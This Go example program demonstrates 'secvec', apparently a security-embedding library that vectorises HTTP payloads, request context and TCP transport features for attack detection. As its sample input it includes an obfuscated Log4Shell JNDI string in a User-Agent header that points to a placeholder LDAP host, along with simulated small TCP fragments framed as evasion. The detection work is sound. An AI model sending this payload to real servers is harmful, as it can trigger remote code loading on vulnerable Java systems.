// Example 01 demonstrates secvec's unified 3-tier Matryoshka vector architecture
// PVec(64) ⊂ PVec2x(128) ⊂ PVec4x(256), bit-level prefix identity, and white-box /
// grey-box / opaque explainability across L7 Payload, HTTP Context, and L4 Transport.
package main

import (
	"fmt"

	"github.com/yaklang/secvec"
)

func main() {
	fmt.Println("=== 1. secvec 三层套娃维度可解释性分布 ===")
	for _, dim := range []int{secvec.DimPVec, secvec.DimPVec2x, secvec.DimPVec4x} {
		wb, gb, op := secvec.DimCountSummary(dim)
		fmt.Printf("  %3d 维 -> 白盒直读(whitebox)=%3d (%.1f%%) | 灰盒频谱(greybox)=%2d | 机器全息指纹(opaque)=%2d\n",
			dim, wb, float64(wb)*100/float64(dim), gb, op)
	}

	// 构造一条嵌套混淆的 Log4Shell 请求 + TCP 微小分片绕过上下文
	rawReq := []byte("GET /api/v1/profile HTTP/1.1\r\n" +
		"Host: app.example.com\r\n" +
		"User-Agent: ${${lower:j}ndi:${lower:l}dap://198.51.100.8:1389/Exploit}\r\n\r\n")
	rawResp := []byte("HTTP/1.1 500 Internal Server Error\r\nContent-Type: text/plain\r\n\r\nException in thread \"main\" java.lang.NullPointerException")
	wire := &secvec.WireInput{
		DstPort: 8080,
		Packets: []secvec.WirePacket{
			{Dir: secvec.DirClientToServer, PayloadLen: 7, TCPFlags: secvec.TCPFlagPSH | secvec.TCPFlagACK, WinSize: 4096, IATMs: 2},
			{Dir: secvec.DirClientToServer, PayloadLen: 9, TCPFlags: secvec.TCPFlagPSH | secvec.TCPFlagACK, WinSize: 4096, IATMs: 2, IsRetrans: true},
			{Dir: secvec.DirClientToServer, PayloadLen: 8, TCPFlags: secvec.TCPFlagPSH | secvec.TCPFlagACK, WinSize: 4096, IATMs: 3},
		},
	}

	fd := secvec.DissectHTTP(rawReq, rawResp, secvec.FlowMeta{LatencyMs: 35})
	pvec := fd.AggPayloadVec
	p2x := fd.Vec2x
	p4x := secvec.Upgrade2xWithWire(p2x, wire, rawReq)

	fmt.Println("\n=== 2. 严格比特级前缀恒等校验 (Prefix Identity) ===")
	fmt.Printf("  p4x.To2x() == p2x   : %v\n", p4x.To2x() == p2x)
	fmt.Printf("  p2x.ToPVec() == pvec: %v\n", p2x.ToPVec() == pvec)
	up4 := pvec.Upgrade4x()
	fmt.Printf("  pvec.Upgrade4x() 未采集掩码位: has_http_ctx=%.1f, has_transport_ctx=%.1f\n",
		up4[secvec.Dim2xHasHTTPCtx], up4[secvec.Dim4xHasTransportCtx])

	fmt.Println("\n=== 3. PVec4x (256d) 跨协议栈 Top-12 白盒激活维度拆解 ===")
	for i, exp := range p4x.ExplainWhiteBox(12) {
		fmt.Printf("  #%02d [Tier-%d | d=%3d] %-23s (%s) = %.3f\n",
			i+1, exp.Tier, exp.Index, exp.Name, exp.CNName, exp.Value)
	}

	fmt.Println("\n=== 4. 难负例 (含 select/from/update/script 的正常工单句子) 在 Tier-2 的抑制特征 ===")
	hardNeg := "Please select active members from the billing group and update the onboarding script tutorial."
	hn2x := secvec.EmbedPayload2xString(hardNeg)
	fmt.Printf("  Input : %q\n", hardNeg)
	fmt.Printf("  Summary: %s\n", hn2x.FormatSummary(6))
}
